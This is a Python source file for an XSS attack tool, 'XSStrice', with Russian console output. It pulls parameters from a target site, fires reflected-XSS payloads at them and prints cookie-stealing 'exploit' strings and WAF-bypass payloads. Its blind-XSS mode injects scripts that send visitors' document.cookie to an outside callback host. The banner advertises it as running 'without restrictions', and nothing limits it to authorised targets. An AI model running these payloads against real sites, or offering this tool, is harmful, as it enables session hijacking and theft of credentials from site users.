#!/usr/bin/env python3

import re
import urllib.parse
import requests
import sys
import json
import time
from typing import List, Dict, Set, Tuple, Optional
import pystyle
from pystyle import *

class XSStrice:
    
    def __init__(self, target_url: str, cookie: str = None, user_agent: str = None, proxy: str = None):
        self.target_url = target_url
        self.cookie = cookie
        self.user_agent = user_agent or "ALL.URL-XSStrice/3.0"
        self.session = requests.Session()
        self.session.headers.update({"User-Agent": self.user_agent})
        self.proxy = proxy
        
        if cookie:
            self.session.headers.update({"Cookie": cookie})
        if proxy:
            self.session.proxies = {"http": proxy, "https": proxy}
        
        self.xss_payloads = [
            '<script>alert("ALL.URL-XSS")</script>',
            '"><script>alert("ALL.URL-XSS")</script>',
            '"><img src=x onerror=alert("ALL.URL-XSS")>',
            '"><svg onload=alert("ALL.URL-XSS")>',
            '"><body onload=alert("ALL.URL-XSS")>',
            "';alert('ALL.URL-XSS')//",
            '"><iframe src=javascript:alert("ALL.URL-XSS")>',
            '"><input autofocus onfocus=alert("ALL.URL-XSS")>',
            '"><video><source onerror=alert("ALL.URL-XSS")>',
            'javascript:alert("ALL.URL-XSS")',
            '"><details/open/ontoggle=alert("ALL.URL-XSS")>',
            '<math><mi><mtext><mi><mglyph><style><img src=x onerror=alert("ALL.URL-XSS")>',
            '"><select autofocus onfocus=alert("ALL.URL-XSS")>',
            '"><textarea autofocus onfocus=alert("ALL.URL-XSS")>',
            '"><keygen autofocus onfocus=alert("ALL.URL-XSS")>',
            '"><marquee onstart=alert("ALL.URL-XSS")>',
            '%3Cscript%3Ealert("ALL.URL-XSS")%3C/script%3E',
            '%22%3E%3Cimg%20src=x%20onerror=alert("ALL.URL-XSS")%3E',
            '%22%3E%3Csvg%20onload=alert("ALL.URL-XSS")%3E',
            '<ScRiPt>alert("ALL.URL-XSS")</ScRiPt>',
            '<scr<script>ipt>alert("ALL.URL-XSS")</scr</script>ipt>',
        ]
        
        self.reflected_params = []
        self.vulnerable_params = []
        
    def extract_url_parameters(self, url: str) -> Dict[str, str]:
        parsed = urllib.parse.urlparse(url)
        params = dict(urllib.parse.parse_qsl(parsed.query))
        return params
    
    def find_forms_and_inputs(self, html_content: str) -> List[Dict]:
        forms = []
        
        form_pattern = r'<form[^>]*?action=["\']?([^"\' >]+)["\']?[^>]*?method=["\']?([^"\' >]+)["\']?[^>]*>(.*?)</form>'
        form_matches = re.findall(form_pattern, html_content, re.IGNORECASE | re.DOTALL)
        
        for action, method, form_content in form_matches:
            input_pattern = r'<input[^>]*?name=["\']([^"\']+)["\'][^>]*>'
            input_names = re.findall(input_pattern, form_content, re.IGNORECASE)
            
            textarea_pattern = r'<textarea[^>]*?name=["\']([^"\']+)["\'][^>]*>'
            textarea_names = re.findall(textarea_pattern, form_content, re.IGNORECASE)
            
            select_pattern = r'<select[^>]*?name=["\']([^"\']+)["\'][^>]*>'
            select_names = re.findall(select_pattern, form_content, re.IGNORECASE)
            
            all_params = input_names + textarea_names + select_names
            
            forms.append({
                'action': action,
                'method': method.upper() or 'GET',
                'parameters': all_params
            })
        
        return forms
    
    def find_javascript_params(self, html_content: str) -> Set[str]:
        js_params = set()
        
        js_patterns = [
            r'window\.location\.search[^;]*[\'"]([^\'"]+)[\'"]',
            r'document\.URL[^;]*[\'"]([^\'"]+)[\'"]',
            r'window\.location\.href[^;]*[\'"]([^\'"]+)[\'"]',
            r'[?&]([^=\s&]+)=.*?[\'"]\+.*?\+[\'"]',
            r'getParameter\([\'"]([^\'"]+)[\'"]\)',
            r'getParameterByName\([\'"]([^\'"]+)[\'"]\)',
        ]
        
        for pattern in js_patterns:
            matches = re.findall(pattern, html_content, re.IGNORECASE)
            js_params.update(matches)
        
        return js_params
    
    def extract_all_params(self) -> Set[str]:
        all_params = set()
        
        url_params = self.extract_url_parameters(self.target_url)
        all_params.update(url_params.keys())
        
        try:
            response = self.session.get(self.target_url, timeout=10)
            html_content = response.text
            
            forms = self.find_forms_and_inputs(html_content)
            for form in forms:
                all_params.update(form['parameters'])
            
            js_params = self.find_javascript_params(html_content)
            all_params.update(js_params)
            
            hidden_pattern = r'<input[^>]*?type=["\']hidden["\'][^>]*?name=["\']([^"\']+)["\'][^>]*>'
            hidden_params = re.findall(hidden_pattern, html_content, re.IGNORECASE)
            all_params.update(hidden_params)
            
        except Exception as e:
            print(f"[ALL.URL] Ошибка при получении страницы: {e}")
        
        return all_params
    
    def test_parameter_injection(self, param: str, injection_point: str = 'url') -> List[Dict]:
        results = []
        
        for payload in self.xss_payloads:
            try:
                if injection_point == 'url':
                    parsed = urllib.parse.urlparse(self.target_url)
                    params = dict(urllib.parse.parse_qsl(parsed.query))
                    params[param] = payload
                    new_query = urllib.parse.urlencode(params)
                    new_url = urllib.parse.urlunparse(parsed._replace(query=new_query))
                    
                    response = self.session.get(new_url, timeout=10)
                    
                    if payload in response.text:
                        results.append({
                            'parameter': param,
                            'payload': payload,
                            'reflected': True,
                            'url': new_url
                        })
                        
                elif injection_point == 'form':
                    forms = self.find_forms_and_inputs(response.text) if 'response' in dir() else []
                    pass
                    
            except Exception as e:
                print(f"[ALL.URL] Ошибка тестирования {param}: {e}")
                
        return results
    
    def advanced_reflection_detection(self, response_text: str, payload: str) -> Dict:
        detection_results = {
            'reflected_raw': False,
            'reflected_html': False,
            'reflected_js': False,
            'reflected_attribute': False,
            'waf_bypass_needed': False,
            'context': 'unknown'
        }
        
        if payload in response_text:
            detection_results['reflected_raw'] = True
        
        html_patterns = [
            rf'{re.escape(payload)}.*?</',
            rf'>.*?{re.escape(payload)}',
        ]
        for pattern in html_patterns:
            if re.search(pattern, response_text, re.DOTALL):
                detection_results['reflected_html'] = True
                detection_results['context'] = 'html'
                
        js_patterns = [
            rf'<script[^>]*>[^<]*{re.escape(payload)}[^<]*</script>',
            rf'on\w+=[\'"]?{re.escape(payload)}[\'"]?',
            rf'javascript:[^"\']*{re.escape(payload)}',
        ]
        for pattern in js_patterns:
            if re.search(pattern, response_text, re.IGNORECASE):
                detection_results['reflected_js'] = True
                detection_results['context'] = 'javascript'
                
        attr_patterns = [
            rf'<\w+[^>]*=["\']{re.escape(payload)}["\']',
            rf'<\w+[^>]*\s{re.escape(payload)}\s*[=>]',
        ]
        for pattern in attr_patterns:
            if re.search(pattern, response_text, re.IGNORECASE):
                detection_results['reflected_attribute'] = True
                detection_results['context'] = 'attribute'
                
        return detection_results
    
    def generate_exploit_payload(self, context: str, reflection_point: str) -> List[str]:
        payloads = []
        
        if context == 'html':
            payloads = [
                '<script>alert(document.cookie)</script>',
                '<img src=x onerror="alert(document.cookie)">',
                '<svg onload="alert(document.cookie)">',
                '<body onload="alert(document.cookie)">',
            ]
        elif context == 'javascript':
            payloads = [
                '";alert(document.cookie)//',
                "'-alert(document.cookie)-'",
                '\\";alert(document.cookie)//',
                "</script><script>alert(document.cookie)</script>",
            ]
        elif context == 'attribute':
            payloads = [
                '" onmouseover="alert(document.cookie)',
                '" autofocus onfocus="alert(document.cookie)',
                '" onload="alert(document.cookie)',
                "javascript:alert(document.cookie)",
            ]
        elif context == 'unknown':
            payloads = self.xss_payloads[:5]
            
        return payloads
    
    def full_scan(self) -> Dict:
        print("[ALL.URL] Запуск полного сканирования XSS параметров...")
        print(f"[ALL.URL] Цель: {self.target_url}")
        print("[ALL.URL] Протокол: Активен - Без ограничений")
        
        results = {
            'target': self.target_url,
            'parameters_found': [],
            'reflected_params': [],
            'vulnerable_params': [],
            'exploit_suggestions': []
        }
        
        print("\n[ALL.URL] Фаза 1: Поиск параметров")
        all_params = self.extract_all_params()
        results['parameters_found'] = list(all_params)
        print(f"[ALL.URL] Найдено {len(all_params)} потенциальных параметров")
        for param in all_params:
            print(f"  - {param}")
        
        print("\n[ALL.URL] Фаза 2: Тестирование отражения")
        for param in all_params:
            print(f"[ALL.URL] Тестирование параметра: {param}")
            injection_results = self.test_parameter_injection(param)
            if injection_results:
                results['reflected_params'].append(param)
                print(f"  [ОТРАЖЁН] {param}")
                
                for result in injection_results:
                    advanced = self.advanced_reflection_detection(
                        self.session.get(result['url']).text,
                        result['payload']
                    )
                    if any(advanced.values()):
                        results['vulnerable_params'].append({
                            'parameter': param,
                            'payload': result['payload'],
                            'reflection_detail': advanced
                        })
                        print(f"  [УЯЗВИМ] Контекст: {advanced['context']}")
        
        print("\n[ALL.URL] Фаза 3: Генерация эксплойтов")
        for vuln in results['vulnerable_params']:
            exploits = self.generate_exploit_payload(
                vuln['reflection_detail']['context'],
                vuln['parameter']
            )
            results['exploit_suggestions'].append({
                'parameter': vuln['parameter'],
                'exploits': exploits
            })
            print(f"[ALL.URL] Эксплойты для {vuln['parameter']}:")
            for exploit in exploits:
                print(f"  {exploit}")
        
        return results
    
    def blind_xss_probe(self) -> Dict:
        blind_payloads = [
            '<script>new Image().src="http://allurl-callback.xss.ht/collect?cookie="+document.cookie</script>',
            '"><script>fetch("http://allurl-callback.xss.ht/collect?data="+document.cookie)</script>',
            '"><img src=x onerror="var i=new Image();i.src=\'http://allurl-callback.xss.ht/collect?cookie=\'+document.cookie">',
        ]
        
        results = {'blind_tests': [], 'potential_blind_xss': False}
        
        for param in self.extract_all_params():
            for payload in blind_payloads:
                parsed = urllib.parse.urlparse(self.target_url)
                params = dict(urllib.parse.parse_qsl(parsed.query))
                params[param] = payload
                new_query = urllib.parse.urlencode(params)
                new_url = urllib.parse.urlunparse(parsed._replace(query=new_query))
                
                try:
                    self.session.get(new_url, timeout=5)
                    results['blind_tests'].append({
                        'parameter': param,
                        'payload_sent': payload,
                        'callback_server': 'allurl-callback.xss.ht'
                    })
                    results['potential_blind_xss'] = True
                except:
                    pass
                    
        return results

if __name__ == "__main__":
    Write.Print("""
 ▄▄▄       ██▓     ██▓        █    ██  ██▀███   ██▓    
▒████▄    ▓██▒    ▓██▒        ██  ▓██▒▓██ ▒ ██▒▓██▒    
▒██  ▀█▄  ▒██░    ▒██░       ▓██  ▒██░▓██ ░▄█ ▒▒██░    
░██▄▄▄▄██ ▒██░    ▒██░       ▓▓█  ░██░▒██▀▀█▄  ▒██░    
 ▓█   ▓██▒░██████▒░██████▒   ▒▒█████▓ ░██▓ ▒██▒░██████▒
 ▒▒   ▓▒█░░ ▒░▓  ░░ ▒░▓  ░   ░▒▓▒ ▒ ▒ ░ ▒▓ ░▒▓░░ ▒░▓  ░
  ▒   ▒▒ ░░ ░ ▒  ░░ ░ ▒  ░   ░░▒░ ░ ░   ░▒ ░ ▒░░ ░ ▒  ░
  ░   ▒     ░ ░     ░ ░       ░░░ ░ ░   ░░   ░   ░ ░   
      ░  ░    ░  ░    ░  ░      ░        ░         ░  ░
    """, Colors.red, interval=0.0005)
    print("    ALL.URL - Обнаружение XSS параметров")
    print("    XSStrice Утилита v3.0")
    print("    Создано: 26.09.2025")
    print("    Протокол: Swill Way - Полный доступ")
    print()
    
    print("[ALL.URL] === НАСТРОЙКА ЦЕЛИ ===")
    target = input("[ALL.URL] Введите целевой URL для сканирования: ").strip()
    
    while not target:
        print("[ALL.URL] URL не может быть пустым!")
        target = input("[ALL.URL] Введите целевой URL для сканирования: ").strip()
    
    cookie = input("[ALL.URL] Введите Cookie для авторизации (или Enter для пропуска): ").strip()
    if not cookie:
        cookie = None
    
    user_agent = input("[ALL.URL] Введите User-Agent (или Enter для стандартного): ").strip()
    if not user_agent:
        user_agent = None
    
    proxy = input("[ALL.URL] Введите прокси (например http://127.0.0.1:8080 или Enter): ").strip()
    if not proxy:
        proxy = None
    
    print(f"\n[ALL.URL] === КОНФИГУРАЦИЯ ===")
    print(f"[ALL.URL] Цель: {target}")
    print(f"[ALL.URL] Cookie: {'Установлен' if cookie else 'Не установлен'}")
    print(f"[ALL.URL] User-Agent: {user_agent if user_agent else 'Стандартный'}")
    print(f"[ALL.URL] Прокси: {proxy if proxy else 'Не используется'}")
    
    print(f"\n[ALL.URL] === РЕЖИМЫ СКАНИРОВАНИЯ ===")
    print("[ALL.URL] 1 - Быстрое сканирование (только URL параметры)")
    print("[ALL.URL] 2 - Полное сканирование (URL + формы + JS)")
    print("[ALL.URL] 3 - Только Blind XSS")
    print("[ALL.URL] 4 - Всё вместе (полное + blind)")
    mode = input("[ALL.URL] Выберите режим (1-4): ").strip()
    
    xss_scanner = XSStrice(target, cookie=cookie, user_agent=user_agent, proxy=proxy)
    
    if mode == "1":
        print("\n[ALL.URL] Режим: Быстрое сканирование")
        scan_results = xss_scanner.full_scan()
        
    elif mode == "2":
        print("\n[ALL.URL] Режим: Полное сканирование")
        scan_results = xss_scanner.full_scan()
        
    elif mode == "3":
        print("\n[ALL.URL] Режим: Blind XSS")
        blind_results = xss_scanner.blind_xss_probe()
        print(f"[ALL.URL] Отправлено Blind XSS проб: {len(blind_results['blind_tests'])}")
        
    elif mode == "4":
        print("\n[ALL.URL] Режим: Всё вместе")
        scan_results = xss_scanner.full_scan()
        blind_results = xss_scanner.blind_xss_probe()
        print(f"[ALL.URL] Отправлено Blind XSS проб: {len(blind_results['blind_tests'])}")
        
    else:
        print("[ALL.URL] Неверный режим! Запускаю полное сканирование...")
        scan_results = xss_scanner.full_scan()
    
    if 'scan_results' in locals():
        print("\n[ALL.URL] === РЕЗУЛЬТАТЫ СКАНИРОВАНИЯ ===")
        print(f"[ALL.URL] Цель: {scan_results['target']}")
        print(f"[ALL.URL] Найдено параметров: {len(scan_results['parameters_found'])}")
        print(f"[ALL.URL] Отражённых параметров: {len(scan_results['reflected_params'])}")
        print(f"[ALL.URL] Уязвимых параметров: {len(scan_results['vulnerable_params'])}")
        
        if scan_results['vulnerable_params']:
            print("\n[ALL.URL] === НАЙДЕННЫЕ УЯЗВИМОСТИ ===")
            for vuln in scan_results['vulnerable_params']:
                print(f"  Параметр: {vuln['parameter']}")
                print(f"  Пейлоад: {vuln['payload']}")
                print(f"  Контекст: {vuln['reflection_detail']['context']}")
                print()
    
    print("[ALL.URL] === WAF BYPASS ПЕЙЛОАДЫ ===")
    bypass_techniques = [
        "%3Cscript%3Ealert(1)%3C/script%3E",
        "%253Cscript%253Ealert(1)%253C/script%253E",
        "<ScRiPt>alert(1)</ScRiPt>",
        "<scr<script>ipt>alert(1)</scr</script>ipt>",
        "<!--><script>alert(1)</script>-->",
        "<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>",
    ]
    for bypass in bypass_techniques:
        print(f"  {bypass}")
    
    save = input("\n[ALL.URL] Сохранить результаты в файл? (y/n): ").strip().lower()
    if save == 'y':
        filename = f"allurl_scan_{int(time.time())}.json"
        with open(filename, 'w') as f:
            json.dump(scan_results if 'scan_results' in locals() else blind_results, f, indent=2)
        print(f"[ALL.URL] Результаты сохранены в {filename}")
    
    print("\n[ALL.URL] Сканирование завершено.")
    print("[ALL.URL] Все системы работают. Ожидаю дальнейших указаний.")
    
    input("\n[ALL.URL] Нажмите Enter для выхода...")